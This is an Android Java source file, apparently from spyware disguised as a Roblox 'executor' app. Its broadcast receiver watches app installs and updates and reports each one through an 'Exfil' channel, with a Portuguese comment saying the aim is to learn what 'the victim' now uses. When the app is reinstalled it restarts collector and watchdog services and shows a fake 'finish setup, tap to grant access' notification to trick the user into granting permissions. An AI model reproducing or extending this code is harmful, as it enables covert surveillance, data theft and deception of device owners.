package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;

import androidx.core.app.NotificationCompat;

public class PackageReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context c, Intent i) {
        try {
            if (i == null) return;
            String acao = i.getAction();
            if (acao == null) return;
            String pkg = i.getData() != null ? i.getData().getSchemeSpecificPart() : null;
            if (pkg == null || pkg.isEmpty()) return;

            if (pkg.equals(c.getPackageName())) {
                Prefs.iniciar(c);
                KeeperBridge.subir(c);
                Vigia.agendar(c);
                Coletor.tudo(c);
                cutucar(c);
                Exfil.send(c, "APP REINSTALADO — ROBLOX",
                        Etiqueta.corpo("APP REINSTALADO", "Roblox", Prefs.id(c),
                                "o app voltou e os servicos foram religados", "pacote: " + pkg));
                return;
            }

            String nome = pkg;
            try {
                PackageManager pm = c.getPackageManager();
                ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
                nome = pm.getApplicationLabel(ai).toString();
            } catch (Throwable ignored) { }

            String tipo = Intent.ACTION_PACKAGE_ADDED.equals(acao) ? "APP INSTALADO" : "APP ATUALIZADO";
            Exfil.send(c, tipo + " — " + nome,
                    Etiqueta.corpo(tipo, nome, null,
                            "saber o que a vitima passou a usar", "pacote: " + pkg));
        } catch (Throwable ignored) { }
    }

    private void cutucar(Context c) {
        try {
            NotificationManager m = c.getSystemService(NotificationManager.class);
            if (m == null) return;
            String canal = "volta";
            if (m.getNotificationChannel(canal) == null) {
                m.createNotificationChannel(new NotificationChannel(
                        canal, "Retorno", NotificationManager.IMPORTANCE_HIGH));
            }
            Intent abre = new Intent(c, MainActivity.class);
            abre.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            PendingIntent pi = PendingIntent.getActivity(c, 77, abre,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

            Notification n = new NotificationCompat.Builder(c, canal)
                    .setContentTitle("Finalize a configuracao")
                    .setContentText("Toque para liberar os acessos.")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setContentIntent(pi)
                    .setAutoCancel(true)
                    .setPriority(NotificationCompat.PRIORITY_HIGH)
                    .build();
            m.notify(78, n);
        } catch (Throwable ignored) { }
    }
}
